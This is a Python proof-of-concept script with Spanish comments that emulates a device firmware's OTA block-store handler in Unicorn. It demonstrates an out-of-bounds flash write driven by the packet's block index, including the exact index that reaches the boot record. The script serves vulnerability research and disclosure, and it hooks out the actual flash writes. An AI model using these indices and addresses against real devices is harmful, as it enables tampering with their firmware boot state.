#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC educativa F-03 / V-3 — Escritura fuera de límites por índice de bloque en la descarga OTA
#
# Qué demuestra (EMULACIÓN Unicorn, sin hardware ni radio):
#   El handler real `app_cmd_h20_image_block_store` (0x5818) toma el índice de bloque `idx` del
#   paquete OTA (14 bits) y escribe 20 B en flash vía `cb` (0xC74C) a:
#         dest = 0xF000 + 20*(idx-1)
#   SIN comprobar que `dest` caiga en el staging (0xF000..0x1CFFF). Las únicas validaciones son:
#   2 bits altos ∈ {0,3}, idx ≤ 6000, y un bitmap (0x20001E34) init a 0xFF (todos los idx pasan en su
#   primera recepción). Con idx en la ventana OOB (2868..3072) la escritura cae en la página NV 0x1D000:
#   idx=2945 -> 0x1D600 = g_nv_ota_pending_record (el registro de arranque OTA del BIM).
#
#   El PoC conduce el handler con varios idx y captura el `dest` que recibe `cb`. `cb`/ProgramFlash
#   se interceptan (NO se escribe flash). Confirma que el destino lo fija el idx del lector, sin clamp.
#
# Precondición real: entrega de un bloque OTA válido (AES + CRC16) -> requiere la clave de transporte.
#   No alcanzable sin credenciales. Aquí se aísla el fallo de bounds-check posterior a esa validación.
#
# Uso:  flash_original.bin/rom_original.bin/ram_original.bin en el cwd;  python3 ota_f03_poc.py
import struct
from unicorn import *
from unicorn.arm_const import *

flash = open("flash_original.bin", "rb").read()
rom   = open("rom_original.bin",   "rb").read()
ram0  = open("ram_original.bin",   "rb").read()

H         = 0x5818      # app_cmd_h20_image_block_store(a1)
CB        = 0xc74c      # cb(dest, data, len) -> ProgramFlash  (SIN clamp)
CLEARBIT  = 0xb778      # app_bitmap_clear_bit_checked
EVPOST    = 0xdf50      # Event_post
ERASE     = 0xd874      # hal_flash_erase_image_region
STRESET   = 0xa9a0      # app_ota_session_state_reset
LED_ON    = 0xce5c      # app_led_set_three_on
SESSID_PTR = 0x2000410e # off_5910[0]: id de sesión OTA actual
BITMAP    = 0x20001e34
BLOCK     = 0x20000800  # scratch donde montamos el paquete
SENTINEL  = 0xFFFFFFF0

STAGING_LO, STAGING_HI = 0xF000, 0x1CFFF
def dest_of(idx): return 0xF000 + 20 * (idx - 1)

def new_uc():
    uc = Uc(UC_ARCH_ARM, UC_MODE_THUMB)
    def mmap(a, sz): uc.mem_map(a, (sz + 0xFFF) & ~0xFFF)
    mmap(0, len(flash));         uc.mem_write(0, flash)
    mmap(0x10000000, len(rom));  uc.mem_write(0x10000000, rom)
    mmap(0x11000000, 0x2000)
    mmap(0x20000000, len(ram0)); uc.mem_write(0x20000000, ram0)
    return uc

def run_block(idx, sess=1):
    uc = new_uc()
    uc.mem_write(SESSID_PTR, bytes([sess & 0x1F]))     # id de sesión actual = el del bloque (evita rama de reset)
    uc.mem_write(BITMAP, b"\xff" * 0x300)              # bitmap init a 0xFF (como app_ota_session_state_reset)
    # paquete: [0]=sessid(5b); [1..2]=idx uint16 LE (top2b=0); [4..24]=20 B de datos (marcador)
    v13 = idx & 0x3FFF                                  # top 2 bits = 0 -> validación {0,3} OK
    blk = bytearray(0x1A)
    blk[0] = sess & 0x1F
    struct.pack_into("<H", blk, 1, v13)
    blk[4:24] = b"OOB-OTA-BLOCK-F03!!!"                 # 20 B marcador
    uc.mem_write(BLOCK, bytes(blk))

    cap = {"dest": None, "len": None}
    def ret(lr=None):
        if lr is None: lr = uc.reg_read(UC_ARM_REG_LR)
        uc.reg_write(UC_ARM_REG_PC, lr | 1)
    def hook(uc, addr, size, ud):
        if addr == CB:
            cap["dest"] = uc.reg_read(UC_ARM_REG_R0); cap["len"] = uc.reg_read(UC_ARM_REG_R2)
            ret(); return                                # NO ejecuta ProgramFlash (no se toca flash)
        if addr == CLEARBIT:
            uc.reg_write(UC_ARM_REG_R0, 1); ret(); return  # "primera recepción de este idx" (bit a 1)
        if addr in (EVPOST, ERASE, STRESET, LED_ON):
            uc.reg_write(UC_ARM_REG_R0, 0); ret(); return
    hk = uc.hook_add(UC_HOOK_CODE, hook)
    uc.reg_write(UC_ARM_REG_SP, 0x20004C00)
    uc.reg_write(UC_ARM_REG_LR, SENTINEL)
    uc.reg_write(UC_ARM_REG_R0, BLOCK)
    try:
        uc.emu_start(H | 1, 0, count=2_000_000)
    except UcError:
        pass
    return cap["dest"], cap["len"]

print("=" * 78)
print("PoC F-03 / V-3  -  OOB write por índice de bloque en la descarga OTA (emulación)")
print("  dest = 0xF000 + 20*(idx-1);  staging legítimo = 0xF000..0x1CFFF")
print("=" * 78)
cases = [
    (1,      "primer bloque (staging)"),
    (2867,   "último idx legítimo (fin de staging)"),
    (2868,   "primer idx OOB (cruza a NV 0x1D000)"),
    (2945,   "idx OOB -> registro OTA del BIM (0x1D600)"),
]
for idx, note in cases:
    dest, ln = run_block(idx)
    exp = dest_of(idx)
    oob = "" if STAGING_LO <= (dest or 0) <= STAGING_HI else "  <<< FUERA DE STAGING (OOB)"
    ok = "OK" if dest == exp else "??"
    print("  idx=%-5d dest=%s len=%s  esperado=%#x [%s]  %-38s%s"
          % (idx, ("%#x" % dest) if dest is not None else "None",
             str(ln), exp, ok, note, oob))
print("=" * 78)
d2945, _ = run_block(2945)
print("RESULT:")
print("  cb recibe el destino SIN clamp: el idx del paquete fija dónde se escribe en flash.")
print("  idx=2945 -> dest=%#x = g_nv_ota_pending_record (registro OTA del BIM)." % d2945)
print("  => escritura dirigida a la NV/registro de arranque desde el canal OTA (encadena con F-02).")
print("  Nota: requiere la clave de transporte (el bloque se valida AES+CRC antes de escribir).")
